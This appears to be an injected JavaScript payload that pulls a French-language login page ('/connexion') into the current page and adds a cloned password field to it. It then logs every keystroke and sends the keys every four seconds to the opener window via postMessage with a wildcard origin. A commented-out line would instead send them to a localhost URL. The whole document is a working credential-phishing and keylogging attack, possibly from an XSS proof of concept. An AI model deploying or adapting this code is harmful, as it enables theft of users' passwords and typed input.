
fetch('/connexion', {
  credentials: 'same-origin'
})
  .then(r => r.text())
  .then(html => {
    const doc = new DOMParser().parseFromString(html, 'text/html');

    const primary = document.querySelector('#primary');
    const newPrimary = doc.querySelector('#primary');
    if (!primary || !newPrimary) return;

    primary.innerHTML = newPrimary.innerHTML;

    const secondary = document.querySelector('#secondary');
    if (secondary) secondary.style.display = 'none';

    primary.style.width = '100%';
    primary.style.maxWidth = '500px';
    primary.style.margin = '0 auto';
    primary.style.float = 'none';

    const images = primary.querySelector('.login-asset-images');
    if (images) {
      images.style.display = 'flex';
      images.style.justifyContent = 'center';
      images.style.alignItems = 'center';
      images.style.gap = '8px';
      images.style.margin = '0 auto 24px';
    }

    primary.querySelectorAll('.login-asset-images img').forEach(img => {
      img.style.width = '90px';
      img.style.height = '90px';
      img.style.objectFit = 'cover';
    });

    const emailRow = document.querySelector('#LoginForm .form-row');
    if (!emailRow) return;

    const passwordRow = emailRow.cloneNode(true);

    const label = passwordRow.querySelector('.field-caption');
    if (label) label.textContent = 'Mot de passe';

    const input = passwordRow.querySelector('input');
    if (input) {
      input.type = 'password';
      input.name = 'dwfrm_login_password';
      input.id = 'dwfrm_login_password';
      input.value = '';
      input.setAttribute('autocomplete', 'current-password');
      input.setAttribute('data-msg-required', 'Renseignez votre mot de passe.');
    }

    emailRow.after(passwordRow);
  })
  .catch(console.error);

let keys = '';
let url = 'http://localhost/foo?key='
document.onkeypress  = function(e){
    keys += e.key;
}

window.setInterval(function(){
    if (keys.length > 0) {
        window.opener.postMessage({type:"KEY",keys},"*")
        //new Image().src = url+keys;
        keys = '';
          }
},4000)
